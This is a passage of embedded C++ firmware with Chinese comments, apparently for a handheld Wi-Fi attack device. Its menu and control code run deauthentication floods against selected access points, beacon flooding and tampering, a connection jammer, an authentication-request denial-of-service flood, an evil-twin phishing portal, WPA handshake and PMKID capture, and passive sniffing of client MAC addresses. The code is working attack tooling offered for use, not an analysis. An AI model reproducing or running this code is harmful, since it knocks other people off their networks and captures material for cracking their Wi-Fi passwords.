  g_webDeauthActive = false;
  deauthAttackRunning = false;
  attackstate = 0;
#if ENABLE_BLE
  stopWebBle();
#endif
  stopAttack();
  stopAttackLED();
  webBatchDeauthClear();   // [v1.8] 清空批量目标
  restoreApChannel();      // [v1.7] 信道拉回管理AP信道(修"停不回热点")
}

// 解析 "AA:BB:CC:DD:EE:FF" 形式的MAC
bool parseMacString(const String& macStr, uint8_t out[6]) {
  int vals[6]; int idx = 0; int cur = 0; bool hasDigit = false;
  for (size_t i = 0; i <= macStr.length() && idx < 6; i++) {
    char c = (i < macStr.length()) ? macStr[i] : ':';
    if (c == ':' || c == '-' ) {
      if (!hasDigit) return false;
      vals[idx++] = cur; cur = 0; hasDigit = false;
    } else if (isxdigit((unsigned char)c)) {
      int v = (c <= '9') ? c - '0' : (toupper((unsigned char)c) - 'A' + 10);
      cur = cur * 16 + v;
      if (cur > 0xFF) return false;
      hasDigit = true;
    } else {
      return false;
    }
  }
  if (idx != 6) return false;
  for (int i = 0; i < 6; i++) out[i] = (uint8_t)vals[i];
  return true;
}

// 网页发起的解除认证攻击（非阻塞，每轮小批量，保证Web服务仍然响应）
void executeWebDeauth() {
  static unsigned long lastRun = 0;
  static unsigned long lastBlink = 0;
  static bool redState = false;
  unsigned long now = millis();
  if (now - lastRun < 100UL) return; // 100ms一轮，避免饿死Web服务
  lastRun = now;
  // [v1.8] 批量轮转: 每轮处理一个目标(跨信道才切信道), 多目标近似均分时间片
  if (g_webDeauthTargets.empty()) {
    setChannelOptimized(g_webDeauthChannel);
    int batch = perdeauth * 3;
    int cnt = 0;
    sendDeauthBatchEnhanced(g_webDeauthBssid, batch, cnt);
    g_webDeauthCount += cnt;
  } else {
    if (g_webDeauthIdx >= g_webDeauthTargets.size()) g_webDeauthIdx = 0;
    WebDeauthTarget &t = g_webDeauthTargets[g_webDeauthIdx];
    setChannelOptimized(t.ch);
    int batch = perdeauth * 3;
    int cnt = 0;
    sendDeauthBatchEnhanced(t.bssid, batch, cnt);
    g_webDeauthCount += cnt;
    g_webDeauthIdx++;
  }
  if (now - lastBlink >= 400UL) {
    redState = !redState;
    digitalWrite(LED_R, redState ? HIGH : LOW);
    lastBlink = now;
  }
}

void startCustomBeaconFromWeb(const String& ssid) {
  beaconAttackRunning = true;
  g_customBeaconSSID = ssid;
  // 使用暴力模式参数
  g_customBeaconStable = false;
  // 设置信标攻击状态代码为4
  becaonstate = 4;
  startAttackLED();
  Serial.println("=== Web UI: 开始自定义SSID信标攻击 ===");
  Serial.println("SSID: " + g_customBeaconSSID);
}

void executeCustomBeaconFromWeb() {
  static unsigned long lastRun = 0;
  static unsigned long lastBlinkTime = 0;
  static bool redState = false;
  const unsigned long runInterval = 5; // 发送节奏
  const unsigned long blinkInterval = 600;

  unsigned long now = millis();
  if (now - lastBlinkTime >= blinkInterval) {
    redState = !redState;
    digitalWrite(LED_R, redState ? HIGH : LOW);
    lastBlinkTime = now;
  }

  if (!beaconAttackRunning) return;
  if (g_customBeaconSSID.length() == 0) return;

  if (now - lastRun < runInterval) return;
  lastRun = now;

  // mixed/5G/2.4G 由全局 beaconBandMode 控制，与 executeCrossBandBeaconAttackWeb 保持一致
  // 选择一个"原始信道"来驱动跨频段逻辑：若综合/2.4G则以6信道为原始；若5G则以36为原始
  int originalChannel = (beaconBandMode == 1) ? 36 : 6;
  executeCrossBandBeaconAttackWeb(g_customBeaconSSID, originalChannel, g_customBeaconStable);
}


// ============ LED控制函数 ============

// 更新LED状态
void updateLEDs() {
  unsigned long currentTime = millis();
  
  // 检查是否正在抓包，如果是则跳过LED控制
  extern bool hs_sniffer_running;
  if (hs_sniffer_running) {
    return; // 抓包期间不控制LED，由抓包函数控制
  }
  
  // 蓝灯：通电常亮
  digitalWrite(LED_B, HIGH);
  
  // 绿灯：WebUI运行时常亮
  if (web_ui_active) {
    digitalWrite(LED_G, HIGH);
  } else {
    digitalWrite(LED_G, LOW);
  }
  
  // 红灯：攻击时闪烁
  if (deauthAttackRunning || beaconAttackRunning) {
    if (currentTime - lastRedLEDBlink >= RED_LED_BLINK_INTERVAL) {
      redLEDState = !redLEDState;
      digitalWrite(LED_R, redLEDState ? HIGH : LOW);
      lastRedLEDBlink = currentTime;
    }
  } else {
    digitalWrite(LED_R, LOW);
  }
}

// 启动攻击LED指示
void startAttackLED() {
  Serial.println("开始攻击 - 红灯闪烁");
  digitalWrite(LED_R, HIGH);
  lastRedLEDBlink = millis();
}

// 停止攻击LED指示
void stopAttackLED() {
  Serial.println("停止攻击 - 红灯关闭");
  digitalWrite(LED_R, LOW);
}
// 启动WebUI LED指示
void startWebUILED() {
  Serial.println("启动WebUI - 绿灯常亮");
  digitalWrite(LED_G, HIGH);
}

// 关闭WebUI LED指示
void closeWebUILED() {
  Serial.println("关闭WebUI - 绿灯关闭");
  digitalWrite(LED_G, LOW);
}

// 启动抓包LED指示（熄灭所有LED）
void startHandshakeLED() {
  Serial.println("开始抓包 - LED熄灭");
  digitalWrite(LED_R, LOW);
  digitalWrite(LED_G, LOW);
  digitalWrite(LED_B, LOW);
  Serial.println("LED状态已设置为熄灭");
}

// 抓包完成LED指示（绿灯常亮）
void completeHandshakeLED() {
  Serial.println("抓包完成 - 绿灯常亮");
  digitalWrite(LED_R, LOW);
  digitalWrite(LED_G, HIGH);
  digitalWrite(LED_B, LOW);
  Serial.println("LED状态已设置为绿灯常亮");
}
// ============ 通用攻击状态显示函数 ============

// 显示攻击状态页面，包含居中的"源攻击中"文字和闪烁的WiFi图标
void showAttackStatusPage(const char* attackType) {
  static unsigned long lastBlinkTime = 0;
  static bool wifiVisible = true;
  static int blinkCount = 0;
  static bool inBlinkCycle = false;
  const unsigned long BLINK_INTERVAL = 3000; // 3秒闪烁间隔
  const unsigned long BLINK_DURATION = 150; // 每次闪烁持续150ms
  
  unsigned long currentTime = millis();
  
  // 控制WiFi图标每3秒闪烁两下
  if (!inBlinkCycle && (currentTime - lastBlinkTime >= BLINK_INTERVAL)) {
    // 开始新的闪烁周期
    inBlinkCycle = true;
    blinkCount = 0;
    wifiVisible = false; // 开始闪烁，先隐藏
    lastBlinkTime = currentTime;
  }
  
  if (inBlinkCycle) {
    // 在闪烁周期中，每150ms切换一次可见性
    if (currentTime - lastBlinkTime >= BLINK_DURATION) {
      wifiVisible = !wifiVisible;
      lastBlinkTime = currentTime;
      
      if (!wifiVisible) {
        blinkCount++;
        if (blinkCount >= 3) {
          // 完成三下闪烁，结束周期
          inBlinkCycle = false;
          wifiVisible = true; // 恢复常亮状态
          lastBlinkTime = currentTime; // 重置计时器等待下次周期
        }
      }
    }
  }
  
  display.clearDisplay();
  display.setTextColor(SSD1306_WHITE);
  display.setTextSize(1);
  
  // 居中显示攻击类型文字
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 计算文字宽度并居中
  int textWidth = u8g2_for_adafruit_gfx.getUTF8Width(attackType);
  int textX = (display.width() - textWidth) / 2;
  int textY = 25; // 垂直位置
  
  u8g2_for_adafruit_gfx.setCursor(textX, textY);
  u8g2_for_adafruit_gfx.print(attackType);
  
  // 在下方显示WiFi图标（居中）
  if (wifiVisible) {
    int wifiX = (display.width() - 19) / 2; // WiFi图标宽度19像素
    int wifiY = 42; // 图标垂直位置
    display.drawBitmap(wifiX, wifiY, image_wifi_not_connected__copy__bits, 19, 16, WHITE);
  }
  
  display.display();
}

// ============ AP洪水攻击说明页面 ============

// 显示AP洪水攻击功能说明页面
bool showApFloodInfoPage() {
  // 添加去抖变量
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;

  while (true) {
    unsigned long currentTime = millis();

    // 处理返回键
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return false; // 返回首页
    }

    // 处理确认键
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return true; // 继续执行AP洪水攻击
    }

    // 绘制说明页面
    display.clearDisplay();
    display.setTextSize(1);

    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);

    // 三行说明文字（居中）
    const char* line1 = "针对轻量家用路由以及";
    const char* line2 = "随身wifi等设备效果显著";
    const char* line3 = "通常对手机热点无效";

    int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1);
    int w2 = u8g2_for_adafruit_gfx.getUTF8Width(line2);
    int w3 = u8g2_for_adafruit_gfx.getUTF8Width(line3);

    int x1 = (display.width() - w1) / 2;
    int x2 = (display.width() - w2) / 2;
    int x3 = (display.width() - w3) / 2;

    u8g2_for_adafruit_gfx.setCursor(x1, 15);
    u8g2_for_adafruit_gfx.print(line1);
    u8g2_for_adafruit_gfx.setCursor(x2, 30);
    u8g2_for_adafruit_gfx.print(line2);
    u8g2_for_adafruit_gfx.setCursor(x3, 45);
    u8g2_for_adafruit_gfx.print(line3);

    // 操作按钮
    u8g2_for_adafruit_gfx.setCursor(5, 60);
    u8g2_for_adafruit_gfx.print("《 返回");
    u8g2_for_adafruit_gfx.setCursor(85, 60);
    u8g2_for_adafruit_gfx.print("继续 》");

    display.display();

    delay(10); // 短暂延时避免CPU占用过高
  }
}

// ============ 连接干扰说明页面 ============

// 显示连接干扰功能说明页面
bool showLinkJammerInfoPage() {
  // 添加去抖变量
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    
    // 处理返回键
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return false; // 返回首页
    }
    
    // 处理确认键
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return true; // 继续执行连接干扰
    }
    
    // 绘制说明页面
    display.clearDisplay();
    display.setTextSize(1);
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 前三行显示说明文字（居中）
    const char* line1 = "干扰新连接，无法断网";
    const char* line2 = "无视WPA/2/3等协议";
    const char* line3 = "效果因目标设备而异";
    
    // 计算每行文字宽度并居中
    int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1);
    int w2 = u8g2_for_adafruit_gfx.getUTF8Width(line2);
    int w3 = u8g2_for_adafruit_gfx.getUTF8Width(line3);
    
    int x1 = (display.width() - w1) / 2;
    int x2 = (display.width() - w2) / 2;
    int x3 = (display.width() - w3) / 2;
    
    u8g2_for_adafruit_gfx.setCursor(x1, 15);
    u8g2_for_adafruit_gfx.print(line1);
    u8g2_for_adafruit_gfx.setCursor(x2, 30);
    u8g2_for_adafruit_gfx.print(line2);
    u8g2_for_adafruit_gfx.setCursor(x3, 45);
    u8g2_for_adafruit_gfx.print(line3);
    
    // 第四行显示操作按钮
    u8g2_for_adafruit_gfx.setCursor(5, 60);
    u8g2_for_adafruit_gfx.print("《 返回");
    u8g2_for_adafruit_gfx.setCursor(85, 60);
    u8g2_for_adafruit_gfx.print("继续 》");
    
    display.display();
    
    delay(10); // 短暂延时避免CPU占用过高
  }
}

// 显示信标广播篡改功能说明页面
bool showBeaconTamperInfoPage() {
  // 添加去抖变量
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    
    // 处理返回键
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return false; // 返回首页
    }
    
    // 处理确认键
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return true; // 继续执行信标篡改
    }
    
    // 绘制说明页面
    display.clearDisplay();
    display.setTextSize(1);
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 前三行显示说明文字（居中）
    const char* line1 = "尝试吞噬已选目标AP";
    const char* line2 = "发送的信标帧数据";
    const char* line3 = "具体效果不可控";
    
    // 计算每行文字宽度并居中
    int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1);
    int w2 = u8g2_for_adafruit_gfx.getUTF8Width(line2);
    int w3 = u8g2_for_adafruit_gfx.getUTF8Width(line3);
    
    int x1 = (display.width() - w1) / 2;
    int x2 = (display.width() - w2) / 2;
    int x3 = (display.width() - w3) / 2;
    
    u8g2_for_adafruit_gfx.setCursor(x1, 15);
    u8g2_for_adafruit_gfx.print(line1);
    u8g2_for_adafruit_gfx.setCursor(x2, 30);
    u8g2_for_adafruit_gfx.print(line2);
    u8g2_for_adafruit_gfx.setCursor(x3, 45);
    u8g2_for_adafruit_gfx.print(line3);
    
    // 第四行显示操作按钮
    u8g2_for_adafruit_gfx.setCursor(5, 60);
    u8g2_for_adafruit_gfx.print("《 返回");
    u8g2_for_adafruit_gfx.setCursor(85, 60);
    u8g2_for_adafruit_gfx.print("继续 》");
    
    display.display();
    
    delay(10); // 短暂延时避免CPU占用过高
  }
}

// 显示广播黑洞警告页面
bool showBeaconTamperWarningPage() {
  // 添加去抖变量
  unsigned long lastBackTime = 0;
  unsigned long lastOkTime = 0;
  
  while (true) {
    unsigned long currentTime = millis();
    
    // 处理返回键
    if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (currentTime - lastBackTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return false; // 返回首页
    }
    
    // 处理确认键
    if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (currentTime - lastOkTime <= DEBOUNCE_DELAY) continue;
      // 等待按键释放
      while (digitalRead(KEY_OK_PIN()) == LOW) { delay(10); }
      delay(200); // 额外消抖时间
      return true; // 继续执行广播黑洞
    }
    
    // 绘制警告页面
    display.clearDisplay();
    display.setTextSize(1);
    
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 前三行显示警告文字（居中）
    const char* line1 = "此功能可能会导致";
    const char* line2 = "附近部分设备网卡异常";
    const char* line3 = "请谨慎使用！";
    
    // 计算每行文字宽度并居中
    int w1 = u8g2_for_adafruit_gfx.getUTF8Width(line1);
    int w2 = u8g2_for_adafruit_gfx.getUTF8Width(line2);
    int w3 = u8g2_for_adafruit_gfx.getUTF8Width(line3);
    
    int x1 = (display.width() - w1) / 2;
    int x2 = (display.width() - w2) / 2;
    int x3 = (display.width() - w3) / 2;
    
    u8g2_for_adafruit_gfx.setCursor(x1, 15);
    u8g2_for_adafruit_gfx.print(line1);
    u8g2_for_adafruit_gfx.setCursor(x2, 30);
    u8g2_for_adafruit_gfx.print(line2);
    u8g2_for_adafruit_gfx.setCursor(x3, 45);
    u8g2_for_adafruit_gfx.print(line3);
    
    // 第四行显示操作按钮
    u8g2_for_adafruit_gfx.setCursor(5, 60);
    u8g2_for_adafruit_gfx.print("《 返回");
    u8g2_for_adafruit_gfx.setCursor(85, 60);
    u8g2_for_adafruit_gfx.print("继续 》");
    
    display.display();
    
    delay(10); // 短暂延时避免CPU占用过高
  }
}

// ============ 统一菜单动作函数实现 ============
// 所有首页菜单项的动作函数在此实现

void homeActionSelectSSID() {
  drawssid();
}

void homeActionAttackMenu() {
  drawattack();
}

void homeActionQuickScan() {
  // 稳定按键状态，为确认弹窗做准备
  stabilizeButtonState();
  if (showConfirmModal("快速扫描AP/SSID")) {
    drawscan();
  }
}

void homeActionPhishing() {
  if (SelectedVector.empty()) {
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
  } else if (g_webTestLocked || g_webUILocked) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, 20);
    u8g2_for_adafruit_gfx.print("为确保资源完全释放");
    u8g2_for_adafruit_gfx.setCursor(5, 40);
    u8g2_for_adafruit_gfx.print("请重启设备后再次运行");
    u8g2_for_adafruit_gfx.setCursor(5, 60);
    u8g2_for_adafruit_gfx.print("《 返回主菜单");
    display.display();
    while (digitalRead(KEY_BACK_PIN()) != LOW) { delay(10); }
    while (digitalRead(KEY_BACK_PIN()) == LOW) { delay(10); }
  } else {
    if (apWebPageSelectionMenu()) {
      // 稳定按键状态，为确认弹窗做准备
      stabilizeButtonState();
      
      bool confirmed = showConfirmModal("启动钓鱼模式");
      if (confirmed) {
        display.clearDisplay();
        u8g2_for_adafruit_gfx.setFontMode(1);
        u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
        const char* msg = "正在启动...";
        int w = u8g2_for_adafruit_gfx.getUTF8Width(msg);
        int x = (display.width() - w) / 2;
        u8g2_for_adafruit_gfx.setCursor(x, 32);
        u8g2_for_adafruit_gfx.print(msg);
        display.display();
        if (!startWebTest()) {
          showModalMessage("启动失败，请重试");
        }
      }
    }
  }
}

void homeActionConnInterfere() {
  // 连接干扰
  if (SelectedVector.empty()) { 
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return; 
  }
  // 显示连接干扰说明页面
  if (showLinkJammerInfoPage()) {
    stabilizeButtonState();
    // 多选目标时显示确认弹窗
    if (SelectedVector.size() > 1) {
      if (showConfirmModal("建议只选择一个目标", "《 返回", "继续 》")) {
        LinkJammer();
      }
    } else {
      if (showConfirmModal("启动连接干扰")) {
        LinkJammer();
      }
    }
  }
}

void homeActionBeaconTamper() {
  // 广播黑洞
  if (SelectedVector.empty()) { 
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return; 
  }
  // 显示广播黑洞说明页面
  if (showBeaconTamperInfoPage()) {
    // 显示警告页面
    if (showBeaconTamperWarningPage()) {
      stabilizeButtonState();
      // 多选目标时显示确认弹窗
      if (SelectedVector.size() > 3) {
        if (showConfirmModal("目标过多可能影响效果", "《 返回", "继续 》")) {
          BeaconTamper();
        }
      } else {
        if (showConfirmModal("启动广播黑洞")) {
          BeaconTamper();
        }
      }
    }
  }
}

void homeActionApFlood() {
  // 请求发送（认证/关联请求泛洪 / AP洪水攻击）
  if (SelectedVector.empty()) { 
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return; 
  }
  // 先显示AP洪水攻击说明页面；确认则继续，返回则回到主菜单
  if (showApFloodInfoPage()) {
    // 稳定按键状态，为确认弹窗做准备
    stabilizeButtonState();
    // 多选目标时显示确认弹窗
    if (SelectedVector.size() > 1) {
      if (showConfirmModal("建议只选择一个目标", "《 返回", "继续 》")) {
        RequestFlood();
      }
    } else {
      if (showConfirmModal("启动Dos攻击")) {
        RequestFlood();
      }
    }
  }
}

void homeActionAttackDetect() {
  // 攻击检测页面入口
  // 稳定按键状态，为确认弹窗做准备
  stabilizeButtonState();
  if (showConfirmModal("启动攻击帧检测")) {
    drawAttackDetectPage();
  }
}

void homeActionPacketMonitor() {
  // 数据包侦测页面入口
  // 稳定按键状态，为确认弹窗做准备
  stabilizeButtonState();
  if (showConfirmModal("启动数据包监视")) {
    drawPacketDetectPage();
  }
}

void homeActionDeepScan() {
  // 稳定按键状态，为确认弹窗做准备
  stabilizeButtonState();
  if (showConfirmModal("启动深度扫描")) {
    drawDeepScan();
  }
}

// 固件升级入口: 启动Web服务并提示升级页地址
void homeActionOTA() {
  showModalMessage("手机连接热点后", "打开 192.168.1.1/ota");
  delay(1500);
  homeActionWebUI();
}

void homeActionWebUI() {
  // 稳定按键状态，为确认弹窗做准备
  stabilizeButtonState();
  if (showConfirmModal("启动Web UI")) {
    startWebUI();
  }
}

void homeActionQuickCapture() {
  if (SelectedVector.empty()) {
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return;
  }
  
  // 显示抓包模式选择界面
  drawQuickCaptureModeSelection();
}

// ============ 在线客户端探测(v1.3) ============
// 纯监听目标AP, 列出正在通信的客户端MAC(数据帧+关联/认证/解除类管理帧自动学习)
void homeActionStations() {
  if (SelectedVector.empty()) {
    if (showSelectSSIDConfirmModal()) {
      drawssid();
    }
    return;
  }
  stabilizeButtonState();
  if (showConfirmModal("启动在线客户端探测")) {
    drawStationsPage();
  }
}

void drawStationsPage() {
  int selectedIndex = SelectedVector[0];
  WiFiScanResult selected = scan_results[selectedIndex];
  memcpy(_selectedNetwork.bssid, selected.bssid, 6);
  _selectedNetwork.ssid = selected.ssid;
  _selectedNetwork.ch = selected.channel;
  g_stationScanChannel = selected.channel;
  resetKnownClientsAll();
  resetPmkidState();  // 探测期间顺带监听M1, 抓到PMKID是意外之喜
  wext_set_channel(WLAN0_NAME, g_stationScanChannel);
  WiFi.disablePowerSave();
  wifi_set_promisc(RTW_PROMISC_ENABLE_2, rtl8720_sniff_callback, 1);
  g_stationScanRunning = true;
  g_stationScanStartMs = millis();
  int scrollIdx = 0;
  unsigned long lastDraw = 0;
  while (true) {
    if (digitalRead(KEY_UP_PIN()) == LOW) {     // UP: 列表上翻
      delay(200);
      if (scrollIdx > 0) scrollIdx--;
    }
    if (digitalRead(KEY_DOWN_PIN()) == LOW) {   // DOWN: 列表下翻
      delay(200);
      if (scrollIdx < knownClientCount - 2 && knownClientCount > 2) scrollIdx++;
    }
    if (digitalRead(KEY_OK_PIN()) == LOW) {     // OK: 清空重测
      delay(250);
      stabilizeButtonState();
      resetKnownClientsAll();
      g_stationScanStartMs = millis();
      scrollIdx = 0;
    }
    if (digitalRead(KEY_BACK_PIN()) == LOW) {   // BACK: 停止退出
      delay(250);
      stabilizeButtonState();
      break;
    }
    unsigned long now = millis();
    if (now - lastDraw >= 500) {
      lastDraw = now;
      display.clearDisplay();
      u8g2_for_adafruit_gfx.setFontMode(1);
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      u8g2_for_adafruit_gfx.setCursor(5, 15);
      u8g2_for_adafruit_gfx.print("在线客户端探测");
      u8g2_for_adafruit_gfx.setCursor(5, 26);
      String ssidDisplay = utf8TruncateToWidth(_selectedNetwork.ssid, 74);
      u8g2_for_adafruit_gfx.print(ssidDisplay);
      u8g2_for_adafruit_gfx.setCursor(5, 37);
      u8g2_for_adafruit_gfx.print("客户端:");
      u8g2_for_adafruit_gfx.print(knownClientCount);
      u8g2_for_adafruit_gfx.print("/8 ");
      u8g2_for_adafruit_gfx.print((now - g_stationScanStartMs) / 1000);
      u8g2_for_adafruit_gfx.print("s");
      if (knownClientCount == 0) {
        u8g2_for_adafruit_gfx.setCursor(5, 49);
        u8g2_for_adafruit_gfx.print("监听中(有流量即显示)");
      } else {
        int rows = 0;
        for (int i = scrollIdx; i < knownClientCount && rows < 2; i++, rows++) {
          u8g2_for_adafruit_gfx.setCursor(5, 49 + rows * 12);
          u8g2_for_adafruit_gfx.print(macToString((const uint8_t*)knownClients[i], 6));
          u8g2_for_adafruit_gfx.print(" ");
          unsigned long seenAgo = (now - knownClientLastSeenMs[i]) / 1000;
          u8g2_for_adafruit_gfx.print(seenAgo);
          u8g2_for_adafruit_gfx.print("s前");
        }
      }
      display.display();
    }
    delay(20);
  }
  wifi_set_promisc(RTW_PROMISC_DISABLE, nullptr, 0);
  g_stationScanRunning = false;
  Serial.println("[Stations] 探测结束");
}

// 快速抓包模式选择界面
void drawQuickCaptureModeSelection() {
  int modeState = 0; // 0=主动, 1=被动, 2=高效, 3=PMKID
  const char* modeNames[] = {"主动模式", "被动模式", "高效模式", "PMKID模式"};
  
  while (true) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 标题 - 居中显示
    const char* title = "快速抓包模式选择";
    int titleWidth = u8g2_for_adafruit_gfx.getUTF8Width(title);
    int titleCenterX = (display.width() - titleWidth) / 2;
    if (titleCenterX < 0) titleCenterX = 0;
    u8g2_for_adafruit_gfx.setCursor(titleCenterX, 15);
    u8g2_for_adafruit_gfx.print(title);
    
    // 显示模式选项
    for (int i = 0; i < 4; i++) {
      int y = 25 + i * 14; // 增加行间距
      u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
      
      // 计算文字居中位置 - 使用准确的UTF8宽度
      int textWidth = u8g2_for_adafruit_gfx.getUTF8Width(modeNames[i]);
      int centerX = (display.width() - textWidth) / 2;
      if (centerX < 0) centerX = 0;
      
      // 如果是当前选中的选项，在左右两侧显示箭头
      if (i == modeState) {
        // 左侧箭头
        u8g2_for_adafruit_gfx.setCursor(centerX - 15, y + 8);
        u8g2_for_adafruit_gfx.print("-");
        
        // 右侧箭头
        u8g2_for_adafruit_gfx.setCursor(centerX + textWidth + 5, y + 8);
        u8g2_for_adafruit_gfx.print(" -");
      }
      
      // 显示选项文字
      u8g2_for_adafruit_gfx.setCursor(centerX, y + 8);
      u8g2_for_adafruit_gfx.print(modeNames[i]);
    }
    
    
    display.display();
    
    // 按键处理 - 使用防抖机制
    static unsigned long lastKeyTime = 0;
    static bool keyPressed = false;
    
    if (digitalRead(KEY_UP_PIN()) == LOW) {
      if (!keyPressed && millis() - lastKeyTime > 150) {
        keyPressed = true;
        lastKeyTime = millis();
        if (modeState > 0) modeState--;
      }
    } else if (digitalRead(KEY_DOWN_PIN()) == LOW) {
      if (!keyPressed && millis() - lastKeyTime > 150) {
        keyPressed = true;
        lastKeyTime = millis();
        if (modeState < 3) modeState++;
      }
    } else if (digitalRead(KEY_OK_PIN()) == LOW) {
      if (!keyPressed && millis() - lastKeyTime > 150) {
        keyPressed = true;
        lastKeyTime = millis();
        quick_capture_mode = modeState;
        startQuickCapture();
        return;
      }
    } else if (digitalRead(KEY_BACK_PIN()) == LOW) {
      if (!keyPressed && millis() - lastKeyTime > 150) {
        keyPressed = true;
        lastKeyTime = millis();
        return;
      }
    } else {
      keyPressed = false;
    }
    
    delay(20); // 减少主循环延迟
  }
}

// 启动快速抓包
void startQuickCapture() {
  if (SelectedVector.empty()) {
    if (showSelectSSIDConfirmModal()) {
      drawssid(); // 进入AP/SSID选择页面
    }
    return;
  }
  
  // 设置目标网络
  int selectedIndex = SelectedVector[0];
  WiFiScanResult selected = scan_results[selectedIndex];
  memcpy(_selectedNetwork.bssid, selected.bssid, 6);
  _selectedNetwork.ssid = selected.ssid;
  _selectedNetwork.ch = selected.channel;
  AP_Channel = String(selected.channel);
  
  // 配置抓包模式
  if (quick_capture_mode == 3) { // PMKID模式(v1.3): 纯监听抓M1里的PMKID, 无需客户端无需deauth
    g_captureMode = CAPTURE_MODE_PASSIVE;
    g_captureDeauthEnabled = false;
    resetPmkidState();
    Serial.println("[QuickCapture] Mode: PMKID");
  } else if (quick_capture_mode == 1) { // 被动模式
    g_captureMode = CAPTURE_MODE_PASSIVE;
    g_captureDeauthEnabled = false;
    Serial.println("[QuickCapture] Mode: PASSIVE");
  } else if (quick_capture_mode == 2) { // 高效模式
    g_captureMode = CAPTURE_MODE_EFFICIENT;
    g_captureDeauthEnabled = false;
    Serial.println("[QuickCapture] Mode: EFFICIENT");
  } else { // 主动模式
    g_captureMode = CAPTURE_MODE_ACTIVE;
    g_captureDeauthEnabled = true;
    Serial.println("[QuickCapture] Mode: ACTIVE");
  }
  
  Serial.print("[QuickCapture] Target: ");
  Serial.print(_selectedNetwork.ssid);
  Serial.print(" (");
  Serial.print(macToString(_selectedNetwork.bssid, 6));
  Serial.print(") CH");
  Serial.println(_selectedNetwork.ch);
  
  // 重置抓包状态
  isHandshakeCaptured = false;
  handshakeDataAvailable = false;
  resetCaptureData();
  resetGlobalHandshakeData();
  
  // 启动抓包
  quick_capture_active = true;
  quick_capture_completed = false;
  quick_capture_start_time = millis();
  readyToSniff = true;
  hs_sniffer_running = true;
  
  // 显示启动信息
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  u8g2_for_adafruit_gfx.setCursor(5, 30);
  u8g2_for_adafruit_gfx.print("正在启动抓包...");
  display.display();
  delay(1000);
}

// 显示快速抓包进度（非阻塞）
void displayQuickCaptureProgress() {
  static unsigned long lastUpdate = 0;
  unsigned long currentTime = millis();
  
  // 每500ms更新一次显示
  if (currentTime - lastUpdate > 500) {
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    
    // 标题
    u8g2_for_adafruit_gfx.setCursor(5, 15);
    u8g2_for_adafruit_gfx.print("快速抓包进行中...");
    
    // 显示目标网络信息
    u8g2_for_adafruit_gfx.setCursor(5, 25);
    u8g2_for_adafruit_gfx.print("目标: ");
    String ssidDisplay = utf8TruncateToWidth(_selectedNetwork.ssid, 76); // 修复：按像素整字截断，中文不再乱码
